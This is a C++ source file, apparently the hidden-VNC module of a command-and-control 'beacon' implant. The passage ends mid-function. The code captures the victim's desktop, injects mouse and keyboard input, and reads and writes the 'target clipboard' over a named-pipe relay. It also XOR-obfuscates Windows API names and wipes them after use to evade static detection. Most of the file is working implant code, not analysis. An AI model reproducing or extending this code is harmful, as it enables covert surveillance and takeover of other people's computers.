#include "VncRuntime.h"

#include <algorithm>
#include <cstdio>
#include <cstring>
#include <limits>
#include <new>
#include <string>

namespace
{
    constexpr std::uint8_t RelayAttach = 1u;
    constexpr std::uint8_t RelayData = 2u;
    constexpr std::uint8_t RelayDetach = 3u;
    constexpr std::uint8_t RelayNotice = 4u;
    constexpr std::uint8_t RelayShutdown = 5u;
    constexpr std::uint32_t MaximumRelayPayload = 262144u;
    constexpr std::size_t MaximumViewerInput = 1024u * 1024u;
    constexpr std::uint32_t MaximumFramebufferDimension = 32767u;
    constexpr std::uint64_t MaximumFramebufferPixels = 33554432ull;
    constexpr std::uint16_t TileSize = 64u;

    std::uint16_t readLittle16(const std::uint8_t* value) noexcept
    {
        return static_cast<std::uint16_t>(value[0])
            | static_cast<std::uint16_t>(static_cast<std::uint16_t>(value[1]) << 8u);
    }

    std::uint32_t readLittle32(const std::uint8_t* value) noexcept
    {
        return static_cast<std::uint32_t>(value[0])
            | (static_cast<std::uint32_t>(value[1]) << 8u)
            | (static_cast<std::uint32_t>(value[2]) << 16u)
            | (static_cast<std::uint32_t>(value[3]) << 24u);
    }

    std::uint16_t readBig16(const std::uint8_t* value) noexcept
    {
        return static_cast<std::uint16_t>(static_cast<std::uint16_t>(value[0]) << 8u)
            | static_cast<std::uint16_t>(value[1]);
    }

    std::uint32_t readBig32(const std::uint8_t* value) noexcept
    {
        return (static_cast<std::uint32_t>(value[0]) << 24u)
            | (static_cast<std::uint32_t>(value[1]) << 16u)
            | (static_cast<std::uint32_t>(value[2]) << 8u)
            | static_cast<std::uint32_t>(value[3]);
    }

    bool componentMask(
        std::uint16_t maximum,
        std::uint8_t shift,
        std::uint8_t bitsPerPixel,
        std::uint64_t& mask,
        std::uint8_t& bitCount) noexcept
    {
        if (maximum == 0u || (static_cast<std::uint32_t>(maximum + 1u) & maximum) != 0u
            || shift >= bitsPerPixel)
            return false;
        std::uint16_t value = maximum;
        bitCount = 0u;
        while (value != 0u)
        {
            ++bitCount;
            value = static_cast<std::uint16_t>(value >> 1u);
        }
        if (bitCount > bitsPerPixel - shift)
            return false;
        mask = static_cast<std::uint64_t>(maximum) << shift;
        return true;
    }

    void writeBig16(std::uint8_t* output, std::uint16_t value) noexcept
    {
        output[0] = static_cast<std::uint8_t>((value >> 8u) & 0xffu);
        output[1] = static_cast<std::uint8_t>(value & 0xffu);
    }

    void writeBig32(std::uint8_t* output, std::uint32_t value) noexcept
    {
        output[0] = static_cast<std::uint8_t>((value >> 24u) & 0xffu);
        output[1] = static_cast<std::uint8_t>((value >> 16u) & 0xffu);
        output[2] = static_cast<std::uint8_t>((value >> 8u) & 0xffu);
        output[3] = static_cast<std::uint8_t>(value & 0xffu);
    }

    bool validUtf8(const std::uint8_t* bytes, std::size_t length) noexcept
    {
        if (bytes == nullptr || length == 0u)
            return false;
        std::size_t offset = 0u;
        while (offset < length)
        {
            const std::uint8_t first = bytes[offset++];
            std::uint32_t codePoint = 0u;
            std::size_t needed = 0u;
            if (first <= 0x7fu)
                continue;
            if (first >= 0xc2u && first <= 0xdfu)
            {
                codePoint = first & 0x1fu;
                needed = 1u;
            }
            else if (first >= 0xe0u && first <= 0xefu)
            {
                codePoint = first & 0x0fu;
                needed = 2u;
            }
            else if (first >= 0xf0u && first <= 0xf4u)
            {
                codePoint = first & 0x07u;
                needed = 3u;
            }
            else
                return false;
            if (needed > length - offset)
                return false;
            for (std::size_t index = 0u; index < needed; ++index)
            {
                const std::uint8_t continuation = bytes[offset++];
                if ((continuation & 0xc0u) != 0x80u)
                    return false;
                codePoint = (codePoint << 6u) | (continuation & 0x3fu);
            }
            if ((needed == 2u && codePoint >= 0xd800u && codePoint <= 0xdfffu)
                || (needed == 3u && codePoint > 0x10ffffu)
                || (needed == 2u && codePoint < 0x800u)
                || (needed == 3u && codePoint < 0x10000u))
                return false;
        }
        return true;
    }

    bool makeRelayRecord(
        std::uint8_t type,
        const std::uint8_t* data,
        std::uint32_t length,
        std::vector<std::uint8_t>& output) noexcept
    {
        if (length > MaximumRelayPayload || (length != 0u && data == nullptr))
            return false;
        try
        {
            output.resize(static_cast<std::size_t>(length) + 5u);
        }
        catch (...)
        {
            return false;
        }
        output[0] = type;
        output[1] = static_cast<std::uint8_t>(length & 0xffu);
        output[2] = static_cast<std::uint8_t>((length >> 8u) & 0xffu);
        output[3] = static_cast<std::uint8_t>((length >> 16u) & 0xffu);
        output[4] = static_cast<std::uint8_t>((length >> 24u) & 0xffu);
        if (length != 0u)
            std::memcpy(output.data() + 5u, data, length);
        return true;
    }

    // Copies a bounded, NUL-terminated diagnostic into a caller-owned buffer.
    void copyText(char* destination, std::size_t capacity, const char* text) noexcept
    {
        if (destination == nullptr || capacity == 0u)
            return;
        const char* source = text != nullptr ? text : "";
        std::size_t length = std::strlen(source);
        if (length >= capacity)
            length = capacity - 1u;
        std::memcpy(destination, source, length);
        destination[length] = '\0';
    }

    void eraseDecoded(char* text, std::size_t length) noexcept
    {
        volatile char* cursor = text;
        while (length-- != 0u)
            *cursor++ = '\0';
    }

    constexpr std::size_t MaximumDiagnostic = 192u;

    // A beacon started from a service, an SSH session or a session-0 scheduled
    // task has no interactive user desktop to capture or inject into. Report
    // that instead of failing later with an unexplained capture error.
    bool interactiveDesktop(char* reason, std::size_t capacity) noexcept
    {
        static const std::uint8_t userName[] = {
            0xd2u, 0xd4u, 0xc2u, 0xd5u, 0x94u, 0x95u, 0x89u, 0xc3u, 0xcbu, 0xcbu};
        static const std::uint8_t stationName[] = {
            0xe0u, 0xc2u, 0xd3u, 0xf7u, 0xd5u, 0xc8u, 0xc4u, 0xc2u, 0xd4u, 0xd4u,
            0xf0u, 0xceu, 0xc9u, 0xc3u, 0xc8u, 0xd0u, 0xf4u, 0xd3u, 0xc6u, 0xd3u,
            0xceu, 0xc8u, 0xc9u};
        static const std::uint8_t objectName[] = {
            0xe0u, 0xc2u, 0xd3u, 0xf2u, 0xd4u, 0xc2u, 0xd5u, 0xe8u, 0xc5u, 0xcdu,
            0xc2u, 0xc4u, 0xd3u, 0xeeu, 0xc9u, 0xc1u, 0xc8u, 0xd5u, 0xcau, 0xc6u,
            0xd3u, 0xceu, 0xc8u, 0xc9u, 0xf0u};

        DWORD session = 0xFFFFFFFFu;
        if (ProcessIdToSessionId(GetCurrentProcessId(), &session) == 0 || session == 0u)
        {
            copyText(reason, capacity, "No interactive desktop: the beacon runs in Windows"
                " session 0 (service, SSH or scheduled-task context). Run the agent inside"
                " the logged-on user's session to use VNC.");
            return false;
        }

        char module[sizeof(userName) + 1u]{};
        char stationText[sizeof(stationName) + 1u]{};
        char objectText[sizeof(objectName) + 1u]{};
        for (std::size_t index = 0u; index < sizeof(userName); ++index)
            module[index] = static_cast<char>(userName[index] ^ 0xa7u);
        for (std::size_t index = 0u; index < sizeof(stationName); ++index)
            stationText[index] = static_cast<char>(stationName[index] ^ 0xa7u);
        for (std::size_t index = 0u; index < sizeof(objectName); ++index)
            objectText[index] = static_cast<char>(objectName[index] ^ 0xa7u);
        HMODULE user = LoadLibraryA(module);
        eraseDecoded(module, sizeof(module));

        typedef HWINSTA (WINAPI* StationFunction)(void);
        typedef BOOL (WINAPI* ObjectFunction)(HANDLE, int, PVOID, DWORD, LPDWORD);
        StationFunction station = nullptr;
        ObjectFunction object = nullptr;
        if (user != nullptr)
        {
            const FARPROC stationAddress = GetProcAddress(user, stationText);
            const FARPROC objectAddress = GetProcAddress(user, objectText);
            std::memcpy(&station, &stationAddress, sizeof(station));
            std::memcpy(&object, &objectAddress, sizeof(object));
        }
        eraseDecoded(stationText, sizeof(stationText));
        eraseDecoded(objectText, sizeof(objectText));

        bool interactive = false;
        wchar_t name[64]{};
        if (station != nullptr && object != nullptr)
        {
            const HANDLE current = station();
            DWORD needed = 0u;
            if (current != nullptr
                && object(current, UOI_NAME, name, sizeof(name), &needed) != FALSE)
                interactive = lstrcmpiW(name, L"WinSta0") == 0;
        }
        if (user != nullptr)
            (void)FreeLibrary(user);
        if (!interactive)
        {
            copyText(reason, capacity, "No interactive desktop: the beacon does not run on"
                " the interactive window station (WinSta0).");
            return false;
        }
        return true;
    }
}

VncRelayQueue::VncRelayQueue() noexcept
    : slots_{},
      head_(0u),
      tail_(0u),
      count_(0u),
      queuedBytes_(0u),
      lock_(SRWLOCK_INIT),
      changed_(CreateEventW(nullptr, TRUE, FALSE, nullptr)),
      stop_(false),
      gracefulStop_(false),
      failed_(false)
{
}

VncRelayQueue::~VncRelayQueue() noexcept
{
    AcquireSRWLockExclusive(&lock_);
    while (count_ != 0u)
    {
        Record& record = slots_[head_];
        if (record.data != nullptr)
            (void)HeapFree(GetProcessHeap(), 0u, record.data);
        record = Record{};
        head_ = (head_ + 1u) % SlotCount;
        --count_;
    }
    queuedBytes_ = 0u;
    ReleaseSRWLockExclusive(&lock_);
    if (changed_ != nullptr)
        (void)CloseHandle(changed_);
    changed_ = nullptr;
}

bool VncRelayQueue::usable() const noexcept
{
    return changed_ != nullptr;
}

bool VncRelayQueue::enqueue(const std::vector<std::uint8_t>& bytes) noexcept
{
    if (failed_.load() || stop_.load() || gracefulStop_.load())
        return false;
    if (bytes.empty())
    {
        requestFailure();
        return false;
    }

    const std::uint8_t* source = bytes.empty() ? nullptr : bytes.data();
    std::size_t remaining = bytes.size();
    while (remaining != 0u)
    {
        if (remaining < 5u)
        {
            requestFailure();
            return false;
        }
        const std::uint8_t type = source[0];
        const std::uint32_t length = readLittle32(source + 1u);
        if (length > MaximumRelayPayload
            || static_cast<std::size_t>(length) > remaining - 5u
            || (type != RelayAttach && type != RelayData && type != RelayDetach
                && type != RelayShutdown)
            || ((type == RelayAttach || type == RelayDetach || type == RelayShutdown)
                && length != 0u))
        {
            requestFailure();
            return false;
        }

        if (type == RelayShutdown)
        {
            if (remaining != 5u)
            {
                requestFailure();
                return false;
            }
            requestGracefulStop();
            return true;
        }

        std::uint8_t* copy = nullptr;
        if (length != 0u)
        {
            copy = static_cast<std::uint8_t*>(HeapAlloc(GetProcessHeap(), 0u, length));
            if (copy == nullptr)
            {
                requestFailure();
                return false;
            }
            std::memcpy(copy, source + 5u, length);
        }

        bool inserted = false;
        AcquireSRWLockExclusive(&lock_);
        if (count_ < SlotCount && queuedBytes_ <= MaximumQueuedBytes - length)
        {
            slots_[tail_] = Record{type, copy, length};
            tail_ = (tail_ + 1u) % SlotCount;
            ++count_;
            queuedBytes_ += length;
            inserted = true;
        }
        ReleaseSRWLockExclusive(&lock_);

        if (!inserted)
        {
            if (copy != nullptr)
                (void)HeapFree(GetProcessHeap(), 0u, copy);
            requestFailure();
            return false;
        }
        if (changed_ != nullptr)
            (void)SetEvent(changed_);

        source += static_cast<std::size_t>(length) + 5u;
        remaining -= static_cast<std::size_t>(length) + 5u;
    }
    return true;
}

bool VncRelayQueue::wait(Record& record, DWORD timeoutMilliseconds) noexcept
{
    record = Record{};
    if (changed_ == nullptr)
        return false;

    while (true)
    {
        if (gracefulStop_.load())
            return false;
        AcquireSRWLockExclusive(&lock_);
        if (count_ != 0u)
        {
            record = slots_[head_];
            slots_[head_] = Record{};
            head_ = (head_ + 1u) % SlotCount;
            --count_;
            queuedBytes_ -= record.length;
            if (count_ == 0u)
                (void)ResetEvent(changed_);
            ReleaseSRWLockExclusive(&lock_);
            return true;
        }
        ReleaseSRWLockExclusive(&lock_);
        if (failed_.load() || stop_.load())
            return false;
        const DWORD result = WaitForSingleObject(changed_, timeoutMilliseconds);
        if (result == WAIT_FAILED)
        {
            requestFailure();
            return false;
        }
        if (result != WAIT_OBJECT_0)
            return false;
    }
}

void VncRelayQueue::release(Record& record) noexcept
{
    if (record.data != nullptr)
        (void)HeapFree(GetProcessHeap(), 0u, record.data);
    record = Record{};
}

void VncRelayQueue::requestStop() noexcept
{
    stop_.store(true);
    if (changed_ != nullptr)
        (void)SetEvent(changed_);
}

void VncRelayQueue::requestFailure() noexcept
{
    failed_.store(true);
    if (changed_ != nullptr)
        (void)SetEvent(changed_);
}

void VncRelayQueue::requestGracefulStop() noexcept
{
    gracefulStop_.store(true);
    if (changed_ != nullptr)
        (void)SetEvent(changed_);
}

bool VncRelayQueue::stopRequested() const noexcept
{
    return stop_.load();
}

bool VncRelayQueue::failed() const noexcept
{
    return failed_.load();
}

bool VncRelayQueue::gracefulStopRequested() const noexcept
{
    return gracefulStop_.load();
}

bool DecodeVncRuntimeConfiguration(
    const std::vector<std::uint8_t>& bytes,
    VncRuntimeConfiguration& configuration) noexcept
{
    configuration = VncRuntimeConfiguration{};
    if (bytes.size() < 9u || bytes[0] != 1u || (bytes[1] & 0xfcu) != 0u
        || bytes[2] < 1u || bytes[2] > 30u || bytes[3] != 0u)
        return false;
    const std::uint16_t port = readLittle16(bytes.data() + 4u);
    const std::uint16_t addressLength = readLittle16(bytes.data() + 6u);
    if (port == 0u || addressLength == 0u || addressLength > 255u
        || bytes.size() != static_cast<std::size_t>(addressLength) + 8u
        || !validUtf8(bytes.data() + 8u, addressLength)
        || (addressLength >= 3u && bytes[8u] == 0xefu
            && bytes[9u] == 0xbbu && bytes[10u] == 0xbfu))
        return false;
    for (std::uint16_t index = 0u; index < addressLength; ++index)
    {
        if (bytes[8u + index] == 0u)
            return false;
    }
    configuration.maxFps = bytes[2];
    configuration.inputEnabled = (bytes[1] & 0x01u) != 0u;
    configuration.clipboardEnabled = (bytes[1] & 0x02u) != 0u;
    configuration.port = port;
    configuration.bindAddressLength = addressLength;
    std::memcpy(configuration.bindAddress, bytes.data() + 8u, addressLength);
    configuration.bindAddress[addressLength] = '\0';
    return true;
}

bool SendVncNotice(
    ExecUnitUtils::CommunicationNamedPipesCommand& pipe,
    const char* text) noexcept
{
    if (text == nullptr)
        return false;
    const std::size_t length = std::strlen(text);
    if (length > MaximumRelayPayload)
        return false;
    std::vector<std::uint8_t> record;
    if (!makeRelayRecord(RelayNotice,
            reinterpret_cast<const std::uint8_t*>(text),
            static_cast<std::uint32_t>(length), record))
        return false;
    try
    {
        return pipe.sendResult(record);
    }
    catch (...)
    {
        return false;
    }
}

namespace
{
    class LocalSurface final
    {
    public:
        LocalSurface() noexcept
            : user_(nullptr), graphics_(nullptr), screen_(nullptr), memory_(nullptr),
              bitmap_(nullptr), previous_(nullptr), pixels_(nullptr), originX_(0),
              originY_(0), width_(0u), height_(0u), previousDpiContext_(nullptr),
              dpiScoped_(false), pressed_{},
              unicodePressed_{}, unicodeCount_(0u), buttons_(0u),
              cursorX_(0xffffu), cursorY_(0xffffu),
              clipboardSequence_(0u), inputRejected_(false), error_{}
        {
            std::memset(&api_, 0, sizeof(api_));
        }

        ~LocalSurface() noexcept
        {
            (void)releaseInputs();
            if (memory_ != nullptr && previous_ != nullptr && api_.selectObject != nullptr)
                (void)api_.selectObject(memory_, previous_);
            if (bitmap_ != nullptr && api_.deleteObject != nullptr)
                (void)api_.deleteObject(bitmap_);
            if (memory_ != nullptr && api_.deleteDC != nullptr)
                (void)api_.deleteDC(memory_);
            if (screen_ != nullptr && api_.releaseDC != nullptr)
                (void)api_.releaseDC(nullptr, screen_);
            if (dpiScoped_ && api_.setThreadDpiAwarenessContext != nullptr)
            {
                (void)api_.setThreadDpiAwarenessContext(previousDpiContext_);
                previousDpiContext_ = nullptr;
                dpiScoped_ = false;
            }
            if (graphics_ != nullptr)
                (void)FreeLibrary(graphics_);
            if (user_ != nullptr)
                (void)FreeLibrary(user_);
        }

        bool initialize() noexcept
        {
            error_[0] = '\0';
            // A session-0 or non-interactive beacon can never show or drive a desktop.
            if (!interactiveDesktop(error_, sizeof(error_)))
                return false;
            if (!loadApi())
            {
                copyText(error_, sizeof(error_),
                    "A required interactive desktop API is unavailable.");
                return false;
            }
            if (api_.setThreadDpiAwarenessContext != nullptr)
            {
                HANDLE previous = api_.setThreadDpiAwarenessContext(
                    reinterpret_cast<HANDLE>(static_cast<INT_PTR>(-4)));
                if (previous == nullptr)
                    previous = api_.setThreadDpiAwarenessContext(
                        reinterpret_cast<HANDLE>(static_cast<INT_PTR>(-3)));
                if (previous != nullptr)
                {
                    previousDpiContext_ = previous;
                    dpiScoped_ = true;
                }
            }
            int x = 0;
            int y = 0;
            int width = 0;
            int height = 0;
            if (!readGeometry(x, y, width, height))
                return false;

            screen_ = api_.getDC(nullptr);
            if (screen_ == nullptr)
            {
                copyText(error_, sizeof(error_),
                    "The interactive desktop could not be opened for capture.");
                return false;
            }
            memory_ = api_.createCompatibleDC(screen_);
            if (memory_ == nullptr)
            {
                copyText(error_, sizeof(error_),
                    "The desktop capture context could not be created.");
                return false;
            }
            originX_ = x;
            originY_ = y;
            if (!createSurface(width, height))
                return false;
            // Fail before the RFB handshake when this desktop cannot be captured.
            return capture();
        }

        bool capture() noexcept
        {
            if (screen_ == nullptr || memory_ == nullptr || pixels_ == nullptr)
            {
                copyText(error_, sizeof(error_), "The desktop capture surface is not initialized.");
                return false;
            }
            SetLastError(ERROR_SUCCESS);
            if (api_.bitBlt(memory_, 0, 0, width_, height_, screen_, originX_, originY_,
                    SRCCOPY | CAPTUREBLT) != FALSE)
                return true;
            if (api_.bitBlt(memory_, 0, 0, width_, height_, screen_, originX_, originY_,
                    SRCCOPY) != FALSE)
                return true;
            std::snprintf(error_, sizeof(error_),
                "The interactive desktop could not be captured (GDI error %lu).",
                static_cast<unsigned long>(GetLastError()));
            return false;
        }

        enum class Geometry : std::uint8_t
        {
            Unchanged,
            Changed,
            Failed
        };

        // Monitor, resolution, scale and RDP changes are picked up between frames
        // instead of leaving a stale capture rectangle and pointer extent.
        Geometry refresh() noexcept
        {
            int x = 0;
            int y = 0;
            int width = 0;
            int height = 0;
            if (!readGeometry(x, y, width, height))
                return Geometry::Failed;
            if (x == originX_ && y == originY_ && width == width_ && height == height_)
                return Geometry::Unchanged;
            if (bitmap_ != nullptr && previous_ != nullptr && previous_ != HGDI_ERROR)
                (void)api_.selectObject(memory_, previous_);
            if (bitmap_ != nullptr)
                (void)api_.deleteObject(bitmap_);
            bitmap_ = nullptr;
            previous_ = nullptr;
            pixels_ = nullptr;
            // The screen DC belongs to the previous topology; take a fresh one.
            if (screen_ != nullptr)
                (void)api_.releaseDC(nullptr, screen_);
            screen_ = api_.getDC(nullptr);
            if (screen_ == nullptr)
            {
                copyText(error_, sizeof(error_),
                    "The changed interactive desktop could not be opened for capture.");
                return Geometry::Failed;
            }
            originX_ = x;
            originY_ = y;
            return createSurface(width, height) ? Geometry::Changed : Geometry::Failed;
        }

        std::uint16_t width() const noexcept { return width_; }
        std::uint16_t height() const noexcept { return height_; }
        const std::uint8_t* pixels() const noexcept { return pixels_; }
        int originX() const noexcept { return originX_; }
        int originY() const noexcept { return originY_; }
        const char* error() const noexcept { return error_; }
        bool physicalCoordinates() const noexcept { return dpiScoped_; }

        // SendInput is refused without a usable error for elevated or secure
        // foreground windows. The session continues; the viewer is told once.
        bool takeInputRejected() noexcept
        {
            const bool rejected = inputRejected_;
            inputRejected_ = false;
            return rejected;
        }

        bool clipboardChanged() const noexcept
        {
            if (api_.getClipboardSequenceNumber == nullptr)
                return false;
            const DWORD sequence = api_.getClipboardSequenceNumber();
            return sequence != 0u && sequence != clipboardSequence_;
        }

        // Copies the target clipboard text as UTF-8. True means the change was
        // consumed; `output` is empty when the clipboard holds no text.
        bool readClipboard(std::vector<std::uint8_t>& output) noexcept
        {
            try
            {
                output.clear();
            }
            catch (...)
            {
                return false; // Defensive containment for allocation failure only.
            }
            if (api_.getClipboardSequenceNumber == nullptr || api_.openClipboard == nullptr)
                return false;
            const DWORD sequence = api_.getClipboardSequenceNumber();
            if (sequence == 0u || sequence == clipboardSequence_)
                return false;
            // Another task holds the clipboard: leave the change pending.
            if (api_.openClipboard(nullptr) == FALSE)
                return false;
            clipboardSequence_ = sequence;
            if (api_.isClipboardFormatAvailable != nullptr
                && api_.isClipboardFormatAvailable(CF_UNICODETEXT) != FALSE
                && api_.getClipboardData != nullptr)
            {
                const HANDLE data = api_.getClipboardData(CF_UNICODETEXT);
                const wchar_t* text = data != nullptr
                    ? static_cast<const wchar_t*>(GlobalLock(data)) : nullptr;
                if (text != nullptr)
                {
                    const SIZE_T bytes = GlobalSize(data);
                    SIZE_T count = 0u;
                    // 65536 UTF-16 units stay below the relay bound in UTF-8.
                    while (count < bytes / sizeof(wchar_t) && count < 65536u
                        && text[count] != L'\0')
                        ++count;
                    const int wide = static_cast<int>(count);
                    const int needed = WideCharToMultiByte(CP_UTF8, WC_ERR_INVALID_CHARS,
                        text, wide, nullptr, 0, nullptr, nullptr);
                    if (needed > 0)
                    {
                        try
                        {
                            output.resize(static_cast<std::size_t>(needed));
                        }
                        catch (...)
                        {
                            output.clear();
                        }
                        if (!output.empty()
                            && WideCharToMultiByte(CP_UTF8, WC_ERR_INVALID_CHARS, text, wide,
                                reinterpret_cast<char*>(output.data()), needed, nullptr, nullptr) != needed)
                            output.clear();
                    }
                    (void)GlobalUnlock(data);
                }
            }
            (void)api_.closeClipboard();
            return true;
        }

        // The move and its button transitions travel in one SendInput batch, so a
        // click always lands where the viewer drew the pointer even when the
        // physical mouse moves at the same time. Coordinates are normalised to
        // pixel centres of the captured virtual-desktop union.
        bool setPointer(std::uint16_t x, std::uint16_t y, std::uint8_t mask) noexcept
        {
            if (width_ == 0u || height_ == 0u)
                return false;
            if (x >= width_)
                x = static_cast<std::uint16_t>(width_ - 1u);
            if (y >= height_)
                y = static_cast<std::uint16_t>(height_ - 1u);

            INPUT events[5]{};
            std::uint8_t eventButtons[5] = {};
            UINT count = 0u;
            const bool moved = x != cursorX_ || y != cursorY_;
            if (moved)
            {
                events[count].type = INPUT_MOUSE;
                events[count].mi.dx = normalizeAbsoluteCoordinate(x, width_);
                events[count].mi.dy = normalizeAbsoluteCoordinate(y, height_);
                events[count].mi.dwFlags = MOUSEEVENTF_MOVE | MOUSEEVENTF_ABSOLUTE
                    | MOUSEEVENTF_VIRTUALDESK;
                ++count;
            }

            const DWORD downFlags[3] = {
                MOUSEEVENTF_LEFTDOWN, MOUSEEVENTF_MIDDLEDOWN, MOUSEEVENTF_RIGHTDOWN};
            const DWORD upFlags[3] = {
                MOUSEEVENTF_LEFTUP, MOUSEEVENTF_MIDDLEUP, MOUSEEVENTF_RIGHTUP};
            for (std::uint8_t index = 0u; index < 3u; ++index)
            {
                const std::uint8_t bit = static_cast<std::uint8_t>(1u << index);
                if (((mask ^ buttons_) & bit) == 0u)
                    continue;
                events[count].type = INPUT_MOUSE;
                events[count].mi.dwFlags = (mask & bit) != 0u
                    ? downFlags[index] : upFlags[index];
                eventButtons[count] = bit;
                ++count;
            }
            if ((mask & 0x08u) != 0u && (buttons_ & 0x08u) == 0u)
            {
                events[count].type = INPUT_MOUSE;
                events[count].mi.mouseData = WHEEL_DELTA;
                events[count].mi.dwFlags = MOUSEEVENTF_WHEEL;
                ++count;
            }
            if ((mask & 0x10u) != 0u && (buttons_ & 0x10u) == 0u)
            {
                events[count].type = INPUT_MOUSE;
                events[count].mi.mouseData = static_cast<DWORD>(-WHEEL_DELTA);
                events[count].mi.dwFlags = MOUSEEVENTF_WHEEL;
                ++count;
            }

            const UINT applied = count == 0u ? 0u
                : api_.sendInput(count, events, sizeof(INPUT));
            if (applied != count)
            {
                // SendInput is refused without a usable error when a higher
                // integrity or secure window owns the foreground. The desktop
                // session stays usable; only the rejected events are dropped.
                inputRejected_ = true;
            }
            for (UINT index = 0u; index < applied; ++index)
            {
                if (eventButtons[index] == 0u)
                {
                    if ((events[index].mi.dwFlags & MOUSEEVENTF_MOVE) != 0u)
                    {
                        cursorX_ = x;
                        cursorY_ = y;
                    }
                    continue;
                }
                if ((events[index].mi.dwFlags & (MOUSEEVENTF_LEFTDOWN
                        | MOUSEEVENTF_MIDDLEDOWN | MOUSEEVENTF_RIGHTDOWN)) != 0u)
                    buttons_ = static_cast<std::uint8_t>(buttons_ | eventButtons[index]);
                else
                    buttons_ = static_cast<std::uint8_t>(buttons_ & ~eventButtons[index]);
            }
            // Wheel bits are edge-triggered pseudo-buttons, not held buttons.
            buttons_ = static_cast<std::uint8_t>((buttons_ & 0x07u) | (mask & 0x18u));
            return true;
        }

        bool setKey(std::uint32_t keysym, bool down) noexcept
        {
            const WORD virtualKey = keysymToVirtualKey(keysym);
            if (virtualKey != 0u)
            {
                INPUT event{};
                event.type = INPUT_KEYBOARD;
                event.ki.wVk = virtualKey;
                event.ki.dwFlags = (isExtendedVirtualKey(virtualKey)
                    ? KEYEVENTF_EXTENDEDKEY : 0u) | (down ? 0u : KEYEVENTF_KEYUP);
                if (api_.sendInput(1u, &event, sizeof(INPUT)) != 1u)
                    return false;
                if (virtualKey < 256u)
                    pressed_[virtualKey] = down;
                return true;
            }

            std::uint32_t codePoint = keysym;
            if ((keysym & 0xff000000u) == 0x01000000u)
                codePoint = keysym & 0x00ffffffu;
            if (codePoint < 0x20u || codePoint > 0x10ffffu
                || (codePoint >= 0xd800u && codePoint <= 0xdfffu))
                return false;
            WORD scans[2]{};
            UINT count = 1u;
            if (codePoint <= 0xffffu)
                scans[0] = static_cast<WORD>(codePoint);
            else
            {
                codePoint -= 0x10000u;
                scans[0] = static_cast<WORD>(0xd800u | (codePoint >> 10u));
                scans[1] = static_cast<WORD>(0xdc00u | (codePoint & 0x3ffu));
                count = 2u;
            }
            for (UINT index = 0u; index < count; ++index)
            {
                if (down && unicodeCount_ >= 128u && !hasUnicodeScan(scans[index]))
                    return false;
                INPUT event{};
                event.type = INPUT_KEYBOARD;
                event.ki.wScan = scans[index];
                event.ki.dwFlags = KEYEVENTF_UNICODE | (down ? 0u : KEYEVENTF_KEYUP);
                if (api_.sendInput(1u, &event, sizeof(INPUT)) != 1u)
                    return false;
                if (down)
                    rememberUnicodeScan(scans[index]);
                else
                    forgetUnicodeScan(scans[index]);
            }
            return true;
        }

        bool setClipboard(const std::uint8_t* bytes, std::size_t length) noexcept
        {
            if ((length != 0u && bytes == nullptr) || length > MaximumRelayPayload)
                return false;
            int characters = MultiByteToWideChar(
                CP_UTF8, MB_ERR_INVALID_CHARS,
                reinterpret_cast<LPCCH>(bytes), static_cast<int>(length), nullptr, 0);
            const bool utf8 = length == 0u || characters != 0;
            if (!utf8)
                characters = static_cast<int>(length); // RFB 3.8 legacy Latin-1 cut text.
            const std::size_t allocationCharacters = static_cast<std::size_t>(characters) + 1u;
            if (allocationCharacters > ((std::numeric_limits<std::size_t>::max)()
                / sizeof(wchar_t)))
                return false;
            HGLOBAL allocation = GlobalAlloc(GMEM_MOVEABLE | GMEM_ZEROINIT,
                allocationCharacters * sizeof(wchar_t));
            if (allocation == nullptr)
                return false;
            wchar_t* text = static_cast<wchar_t*>(GlobalLock(allocation));
            if (text == nullptr)
            {
                (void)GlobalFree(allocation);
                return false;
            }
            bool converted = length == 0u;
            if (!converted && utf8)
                converted = MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS,
                    reinterpret_cast<LPCCH>(bytes), static_cast<int>(length),
                    text, characters) == characters;
            else if (!converted)
            {
                for (std::size_t index = 0u; index < length; ++index)
                    text[index] = static_cast<wchar_t>(bytes[index]);
                converted = true;
            }
            text[characters] = L'\0';
            (void)GlobalUnlock(allocation);
            if (!converted)
            {
                (void)GlobalFree(allocation);
                return false;
            }

            bool opened = false;
            for (unsigned attempt = 0u; attempt < 5u; ++attempt)
            {
                if (api_.openClipboard(nullptr) != FALSE)
                {
                    opened = true;
                    break;
                }
                Sleep(10u);
            }
            if (!opened)
            {
                (void)GlobalFree(allocation);
                return false;
            }
            const bool success = api_.emptyClipboard() != FALSE
                && api_.setClipboardData(CF_UNICODETEXT, allocation) != nullptr;
            (void)api_.closeClipboard();
            if (!success)
                (void)GlobalFree(allocation);
            // Own writes must not be echoed back to the viewer as target changes.
            if (success && api_.getClipboardSequenceNumber != nullptr)
                clipboardSequence_ = api_.getClipboardSequenceNumber();
            return success;
        }

        bool releaseInputs() noexcept
        {
            if (api_.sendInput == nullptr)
                return unicodeCount_ == 0u && buttons_ == 0u;
            bool released = true;
            for (UINT key = 1u; key < 256u; ++key)
            {
                if (!pressed_[key])
                    continue;
                INPUT event{};
                event.type = INPUT_KEYBOARD;
                event.ki.wVk = static_cast<WORD>(key);
                event.ki.dwFlags = KEYEVENTF_KEYUP
                    | (isExtendedVirtualKey(static_cast<WORD>(key))
                        ? KEYEVENTF_EXTENDEDKEY : 0u);
                if (api_.sendInput(1u, &event, sizeof(INPUT)) == 1u)
                    pressed_[key] = false;
                else
                    released = false;
            }
            for (std::size_t index = unicodeCount_; index != 0u;)
            {
                --index;
                const WORD scan = unicodePressed_[index];
                INPUT event{};
                event.type = INPUT_KEYBOARD;
                event.ki.wScan = scan;
                event.ki.dwFlags = KEYEVENTF_UNICODE | KEYEVENTF_KEYUP;
                if (api_.sendInput(1u, &event, sizeof(INPUT)) == 1u)
                {
                    unicodePressed_[index] = unicodePressed_[unicodeCount_ - 1u];
                    --unicodeCount_;
                }
                else
                    released = false;
            }
            const DWORD upFlags[3] = {
                MOUSEEVENTF_LEFTUP, MOUSEEVENTF_MIDDLEUP, MOUSEEVENTF_RIGHTUP};
            for (std::uint8_t index = 0u; index < 3u; ++index)
            {
                const std::uint8_t bit = static_cast<std::uint8_t>(1u << index);
                if ((buttons_ & bit) == 0u)
                    continue;
                INPUT event{};
                event.type = INPUT_MOUSE;
                event.mi.dwFlags = upFlags[index];
                if (api_.sendInput(1u, &event, sizeof(INPUT)) == 1u)
                    buttons_ = static_cast<std::uint8_t>(buttons_ & ~bit);
                else
                    released = false;
            }
            buttons_ = static_cast<std::uint8_t>(buttons_ & 0x07u);
            return released && unicodeCount_ == 0u && buttons_ == 0u;
        }

        bool hasUnicodeScan(WORD scan) const noexcept
        {
